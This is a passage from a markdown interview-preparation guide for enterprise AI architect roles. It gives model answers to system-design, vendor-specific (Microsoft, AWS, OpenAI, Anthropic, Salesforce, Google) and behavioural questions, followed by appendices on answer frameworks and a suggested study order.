> - So: generate the output once, **store it**, and always return the stored result for the same input.
> - Or use deterministic code/rules instead of an LLM.

**Q955.** Design an AI feature for a product where 40% of users are on 3G connections.

<!-- answer -->
> **Answer:**
>
> - Small payloads; compress data.
> - Stream short responses.
> - Cache on device.
> - Text-first UI; avoid heavy media.
> - Retry and resume on bad connections.
> - Offline mode for key features.

**Q956.** Design an AI system with a 10-year data retention and reproducibility requirement.

<!-- answer -->
> **Answer:**
>
> - Store inputs, outputs, model versions, prompts, and data versions in immutable archives for 10 years.
> - Store source documents' versions.
> - Keep copies of any self-hosted model weights.
> - "Reproducibility" = being able to show exactly what happened, not re-running hosted models (they will be retired).

**Q957.** Design an AI platform for a company that acquires 4 companies per year.

<!-- answer -->
> **Answer:**
>
> - A standard AI platform and a playbook for bringing acquired companies onto it.
> - Integration steps: identity, data connectors, gateway, governance.
> - Allow temporary coexistence of their tools.
> - Repeatable 6–12 month integration plan.

**Q958.** Design an AI system where the model is one of five ensemble decision sources.

<!-- answer -->
> **Answer:**
>
> - The LLM gives a score or recommendation with confidence and reasons.
> - Combine with the other four sources using rules or a weighted model.
> - Validate the LLM's accuracy and weight it based on performance.
> - Humans review conflicts.

**Q959.** Design an AI capability that must be sold as a product to 500 enterprise customers.

<!-- answer -->
> **Answer:**
>
> - Multi-tenant SaaS with strong isolation; dedicated option for big customers.
> - Admin console, SSO, usage limits, audit logs.
> - Configurable per customer.
> - Security certifications, SLAs, support.
> - Usage-based pricing.

**Q960.** Design your ideal enterprise AI reference architecture, then critique it yourself.

<!-- answer -->
> **Answer:** **Ideal:** AI gateway → orchestration and agents → permission-aware RAG → MCP tools → evaluation → observability → governance, across multiple regions with private networking.
>
> **Self-critique:** it's complex and expensive for small companies; many shared layers can become bottlenecks; it depends heavily on a few model providers; and teams may find it slow to adopt. Start with fewer pieces and grow based on real needs.

---

[↑ Back to contents](#contents)

<a id="section-12"></a>

## Section 12 — Company-Specific & Behavioral (Q961–Q1000)

### 12.1 Microsoft (Q961–Q967)

**Q961.** `[MSFT]` Walk me through how you'd position Azure AI Foundry against a customer's existing multi-cloud strategy.

<!-- answer -->
> **Answer:**
>
> - Understand their multi-cloud reasons first.
> - Position Foundry as **one place for many models** (OpenAI and others), with Azure security, Entra ID, and Microsoft 365 integration.
> - Show it can coexist: use it for workloads near Microsoft data, keep other clouds where they fit.
> - Suggest a pilot use case with clear value.

**Q962.** `[MSFT]` A customer has Copilot licenses but low adoption. Diagnose architecturally and organizationally.

<!-- answer -->
> **Answer:** **Architecture:** check data access (is the content well organized and permissions correct?), integrations with key systems, and whether answers are useful.
>
> **Organization:** training, use cases per role, champions, leadership support, and measuring usage.
>
> Fix both: clean up data, add connectors, train users with real scenarios.

**Q963.** `[MSFT]` Design a solution that extends Microsoft 365 Copilot with custom enterprise data.

<!-- answer -->
> **Answer:**
>
> - Use **Copilot connectors** to bring enterprise data into Microsoft Graph.
> - Build **Copilot agents/plugins** (for example with Copilot Studio or API plugins) to call internal systems.
> - Respect permissions; secure with Entra ID.
> - Test and monitor usage.

**Q964.** `[MSFT]` How would you handle a customer who wants Azure OpenAI but is blocked on quota?

<!-- answer -->
> **Answer:**
>
> - Check current quota and usage; request an increase.
> - Use other regions with available capacity (if residency allows).
> - Consider provisioned throughput.
> - Reduce token usage (caching, shorter prompts).
> - Use a gateway to spread load across deployments.

**Q965.** `[MSFT]` Explain the Growth Mindset principle with a concrete example of a technical decision you got wrong.

<!-- answer -->
> **Answer:** **How to answer (STAR):** pick a real mistake — for example choosing a technology that didn't scale or over-engineering a solution.
>
> - **Situation/Task:** what you were building.
> - **Action:** the decision you made and why it seemed right.
> - **Result:** what went wrong (with a number if possible).
> - **Learning:** what you changed — for example now you prototype and test early.
>
> Show that you learned and improved.

**Q966.** `[MSFT]` Describe a time you influenced an architecture decision without authority.

<!-- answer -->
> **Answer:** **How to answer (STAR):** explain how you used **data and relationships**, not authority.
>
> For example: you built a small prototype or test showing the cost or quality difference, talked to key people early, listened to their concerns, and presented options with trade-offs. End with the result and the decision made.

**Q967.** `[MSFT]` How do you handle a partner-led delivery where the partner's architecture is weaker than yours?

<!-- answer -->
> **Answer:**
>
> - Respect the partner and keep the relationship positive.
> - Review their design against requirements and risks; share concerns with evidence.
> - Offer help: reference architectures, workshops, pairing sessions.
> - Agree on fixes for critical issues; escalate only if risks are serious.

### 12.2 Amazon / AWS (Q968–Q975)

**Q968.** `[AWS]` Tell me about a time you dove deep into a problem others had given up on. (Dive Deep)

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe a hard problem (for example an intermittent failure), how you collected data (logs, traces), tested ideas one by one, and found the root cause others missed. Give the result with numbers (for example error rate dropped from 5% to 0.1%).

**Q969.** `[AWS]` Describe a time you disagreed with a decision and committed anyway. (Have Backbone; Disagree and Commit)

<!-- answer -->
> **Answer:** **How to answer (STAR):** explain your disagreement and your reasons (with data), how you shared it respectfully, the final decision, and how you then **fully supported** it. Mention the outcome and what you learned.

**Q970.** `[AWS]` Tell me about a time you delivered results under a hard constraint. (Deliver Results)

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe a hard limit (deadline, budget, team size), what you prioritized or cut, how you managed risk, and the measurable result you delivered.

**Q971.** `[AWS]` Describe a time you simplified an over-engineered design. (Invent and Simplify)

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe a complex design (for example many microservices or a multi-agent system), why it was too complex, what simpler design you proposed (for example a single workflow), and results like lower cost, fewer incidents, or faster delivery.

**Q972.** `[AWS]` Tell me about a time you were wrong about a customer's needs. (Customer Obsession)

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe how you assumed what the customer wanted, discovered you were wrong (through feedback or data), changed course, and what you now do differently (for example talk to real users earlier).

**Q973.** `[AWS]` Write the press release and FAQ for an enterprise AI platform you'd build. (Working Backwards)

<!-- answer -->
> **Answer:** **Press release (short):** "Today we launch [Platform], giving every team a secure way to build AI features in days. Teams get approved models, company knowledge, and built-in safety — with costs tracked per team."
>
> **FAQ examples:** Who is it for? (product teams) • What problem does it solve? (slow, risky, duplicated AI work) • How is data protected? (private networking, access controls) • What does it cost? (usage-based chargeback) • How do we measure success? (time to launch, adoption, savings).

**Q974.** `[AWS]` Design a Bedrock-centric architecture and defend every service choice against a cheaper alternative.

<!-- answer -->
> **Answer:**
>
> - **Bedrock** vs. self-hosting on EC2: no GPU management, many models, enterprise security — cheaper alternative only at very high steady volume.
> - **OpenSearch** vs. pgvector: hybrid search at scale — pgvector is cheaper for small data.
> - **Lambda/ECS** vs. EC2: pay-per-use and less ops.
> - **Step Functions** vs. custom code: durable workflows without building them.
> - **S3** for cheap storage.
>
> Defend each by the requirement it meets; accept cheaper options when requirements are smaller.

**Q975.** `[AWS]` Tell me about a time you raised the bar on a team's technical standards. (Hire and Develop the Best)

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe how you introduced a better practice — for example evaluation tests for prompts, code review checklists, or architecture reviews — how you got buy-in (training, examples), and the result (fewer incidents, better quality).

### 12.3 OpenAI (Q976–Q981)

**Q976.** `[OAI]` A customer is evaluating you against two competitors. Structure the technical evaluation you'd propose.

<!-- answer -->
> **Answer:**
>
> - Agree on the customer's real use cases and success criteria.
> - Build a shared test set from their data.
> - Same conditions for all vendors.
> - Measure quality, latency, cost, security, and integration effort.
> - Blind scoring and a clear decision matrix.

**Q977.** `[OAI]` Design a solution for a customer who wants to move from prototype to 1M users in 90 days.

<!-- answer -->
> **Answer:**
>
> - Week 1–2: harden the prototype — architecture review, security, evals.
> - Week 3–6: build production infrastructure — scaling, caching, monitoring, rate limits.
> - Week 7–10: load test; staged rollout (1% → 10% → 50%).
> - Week 11–13: full launch with on-call and cost controls.

**Q978.** `[OAI]` How do you explain model non-determinism to an enterprise buyer who expects software to be deterministic?

<!-- answer -->
> **Answer:**
>
> - Explain: the model is like a skilled person — given the same question, wording may change, but the meaning should stay the same.
> - Show controls: low randomness, pinned versions, structured outputs, validation, and caching for exact repeats.
> - Focus on **consistent outcomes**, measured with tests.

**Q979.** `[OAI]` Tell me about the most technically ambiguous project you've led.

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe a project with unclear goals or unknown technology, how you reduced ambiguity (interviews, prototypes, small experiments), set clear milestones, and delivered results.

**Q980.** `[OAI]` How do you decide what to build for one customer vs. what to push into the product?

<!-- answer -->
> **Answer:**
>
> - Build for one customer when it's unique to them.
> - Push into the product when many customers need it, it fits the product direction, and it can be maintained.
> - Look for patterns across customers and share feedback with the product team.

**Q981.** `[OAI]` Describe how you'd run a two-week technical POC with a Fortune 100 customer.

<!-- answer -->
> **Answer:**
>
> - **Before:** agree on goals, success criteria, data access, and team.
> - **Week 1:** set up, connect data, build the first version, test on real examples.
> - **Week 2:** improve, measure against criteria, security review.
> - **End:** demo and a clear report with results, costs, risks, and next steps.

### 12.4 Anthropic (Q982–Q988)

**Q982.** `[ANTH]` How do you think about the trade-off between capability and safety in an enterprise deployment?

<!-- answer -->
> **Answer:**
>
> - Capability makes the system useful; safety makes it trustworthy and deployable.
> - Choose controls based on risk: more safety for high-impact actions, lighter for low-risk tasks.
> - Good safety design (approvals, permissions, monitoring) often **enables** more capability, because the business trusts it.

**Q983.** `[ANTH]` A customer wants to remove all guardrails to improve task completion. How do you respond?

<!-- answer -->
> **Answer:**
>
> - Understand which guardrails block which tasks (data).
> - Explain the risks of removing them (data leaks, harmful actions, compliance).
> - Adjust guardrails to reduce false blocks instead of removing them.
> - Test changes with evals.
> - Keep critical protections in place.

**Q984.** `[ANTH]` Describe how you'd help a customer design an agent system they can actually trust.

<!-- answer -->
> **Answer:**
>
> - Start small with limited, well-defined tasks.
> - Least privilege tools; approvals for risky actions.
> - Full logs and observability.
> - Strong evaluation before launch and monitoring after.
> - Increase autonomy gradually as it proves reliable.

**Q985.** `[ANTH]` Explain to a non-technical executive why the model sometimes refuses, and what to do about it.

<!-- answer -->
> **Answer:**
>
> - "The model is designed to avoid harmful or risky responses. Sometimes it is too careful with legitimate requests."
> - Fixes: give clearer business context in instructions, rephrase tasks, and contact the vendor with examples. Measure refusal rates and test changes.

**Q986.** `[ANTH]` Tell me about a time you told a customer their idea was a bad one.

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe the idea, why it was risky or wouldn't work (with evidence), how you explained it respectfully, and the better alternative you proposed. Show the outcome and that the relationship stayed strong.

**Q987.** `[ANTH]` How would you help a customer build an evaluation practice from nothing?

<!-- answer -->
> **Answer:**
>
> 1. Pick one important use case.
> 2. Collect 50–100 real examples with expected answers.
> 3. Define simple scoring (rubric, pass/fail).
> 4. Automate with scripts and an LLM judge (validated by humans).
> 5. Run on every change.
> 6. Grow the dataset with production failures.

**Q988.** `[ANTH]` Design the enterprise deployment story for MCP inside a security-conservative organization.

<!-- answer -->
> **Answer:**
>
> - Start with read-only MCP servers for low-risk data.
> - Central gateway with SSO, policy checks, and audit logs.
> - Allowlist of reviewed servers only.
> - Per-user permissions passed through.
> - Pilot with a small group; expand after security sign-off.

### 12.5 Salesforce (Q989–Q994)

**Q989.** `[SFDC]` Design an AI solution that respects the Salesforce sharing model end to end.

<!-- answer -->
> **Answer:**
>
> - Query Salesforce **as the user** so sharing rules and FLS apply.
> - Never copy records into a shared store without the same permissions.
> - Respect permissions in every tool.
> - Test with different user roles.

**Q990.** `[SFDC]` How do you architect around governor limits when AI triggers bulk data operations?

<!-- answer -->
> **Answer:**
>
> - Use the Bulk API and async processing (Batch Apex, Queueable).
> - Split large jobs into small batches.
> - Rate-limit AI-triggered operations.
> - Monitor limits and retry failures.

**Q991.** `[SFDC]` Design an architecture connecting Data Cloud, an LLM, and a customer-facing experience.

<!-- answer -->
> **Answer:**
>
> - **Data Cloud** unifies customer data.
> - The LLM receives selected, permitted customer context (through the platform's trust layer or a secure API).
> - Generates personalized content or answers.
> - Shown in the customer-facing experience (portal, app).
> - Logging, consent checks, and data minimization.

**Q992.** `[SFDC]` A customer has 12 years of customizations. How do you introduce AI without a rewrite?

<!-- answer -->
> **Answer:**
>
> - Add AI **around** existing customizations: summaries, suggestions, and drafting inside existing pages.
> - Use existing Flows and Apex as tools the AI can call.
> - Start with read-only, low-risk features.
> - Clean up data as needed; avoid big rewrites.

**Q993.** `[SFDC]` Explain how you'd handle AI features across a multi-org Salesforce landscape.

<!-- answer -->
> **Answer:**
>
> - Decide whether to centralize AI in one service that connects to all orgs.
> - Each org connection uses its own permissions.
> - Shared prompts and models; org-specific settings.
> - Consistent governance and logging across orgs.

**Q994.** `[SFDC]` Design the trust and audit story for AI-generated actions inside a CRM.

<!-- answer -->
> **Answer:**
>
> - Every AI action is labeled as AI-generated.
> - Logged with who requested it, what changed, and why.
> - Approval for important changes.
> - Users can review and undo.
> - Reports for compliance.

### 12.6 Google (Q995–Q997)

**Q995.** `[GOOG]` Design an AI system for consumer scale and explain what changes vs. an enterprise design.

<!-- answer -->
> **Answer:** Consumer scale changes:
>
> - Cost per request must be tiny (small models, caching).
> - Huge traffic and spikes (global infrastructure, autoscaling).
> - Abuse protection and safety at scale.
> - Simple features, fast responses.
>
> Enterprise focuses more on permissions, integrations, and compliance.

**Q996.** `[GOOG]` How do you balance model quality against serving cost at billions of requests?

<!-- answer -->
> **Answer:**
>
> - Use the smallest model that meets quality for most traffic.
> - Route hard requests to bigger models.
> - Caching, distillation, and quantization.
> - Measure quality vs. cost carefully; small savings per request matter a lot at billions of requests.

**Q997.** `[GOOG]` Design a Vertex AI architecture with strict data governance via VPC Service Controls.

<!-- answer -->
> **Answer:**
>
> - Put Vertex AI, storage, and BigQuery inside a **VPC Service Controls perimeter** so data can't leave.
> - Private access; CMEK encryption.
> - IAM with least privilege.
> - Audit logs; data classification with policy tags.

### 12.7 Cross-Company Behavioral (Q998–Q1000)

**Q998.** Tell me about the most complex AI architecture you've delivered. What would you change now?

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe the system (scale, components), your role, key decisions and trade-offs, and results with numbers. Then say what you'd change now (for example "add evaluation earlier," "use a simpler design," "use newer models or managed services"). This shows growth.

**Q999.** Describe a time an AI project you led failed. What was the architectural root cause?

<!-- answer -->
> **Answer:** **How to answer (STAR):** describe the project, what failed, and the **architectural** root cause (for example no evaluation set, poor data quality, wrong pattern choice, missing permissions). Explain what you learned and how you now prevent it.

**Q1000.** How do you keep your architecture judgment current in a field that changes every quarter?

<!-- answer -->
> **Answer:**
>
> - Read release notes and papers from major providers regularly.
> - Build small prototypes with new models and features.
> - Keep my own evaluation sets to test claims.
> - Learn from peers, communities, and conferences.
> - Review past decisions every quarter to see if they still hold.

---

[↑ Back to contents](#contents)

<a id="appendix-a"></a>

## Appendix A — Answer Frameworks

**For architecture questions (use in this order):**
1. **Clarify** — users, volume, latency budget, data sensitivity, existing stack, success metric.
2. **Constrain** — state the two or three constraints that will drive the design.
3. **Sketch** — ingestion → storage → retrieval → orchestration → model → guardrails → surface.
4. **Trade off** — name what you gave up and why that was the right call here.
5. **Measure** — quality metric, latency metric, cost metric, and the failure mode you'd alert on.
6. **Evolve** — what changes at 10x scale.

**For diagnostic questions ("why is X broken?"):**
Reproduce → isolate the layer (retrieval / prompt / model / tool / downstream) → check the cheapest hypothesis first → instrument → fix → add the regression test.

**For behavioral questions:** Situation → Task → Action → **Result with a number** → what you'd do differently.

**For trade-off questions:** Never answer "it depends" alone. Answer: "It depends on X. If X is A, I choose 1 because…; if X is B, I choose 2 because…"

[↑ Back to contents](#contents)

<a id="appendix-b"></a>

## Appendix B — Suggested Study Order

| Week | Sections | Focus |
|---|---|---|
| 1 | 1, 10 | Enterprise architecture + patterns vocabulary |
| 2 | 4 | RAG depth — the most-asked topic |
| 3 | 2, 3 | Model-specific fluency and selection frameworks |
| 4 | 5 | Agents and MCP |
| 5 | 6, 7 | Integration and security |
| 6 | 8, 9 | Cost and cloud |
| 7 | 11 | Timed whiteboard practice, 2 per day |
| 8 | 12 | Company-specific and behavioral rehearsal |

[↑ Back to contents](#contents)
<!-- {% endraw %} -->
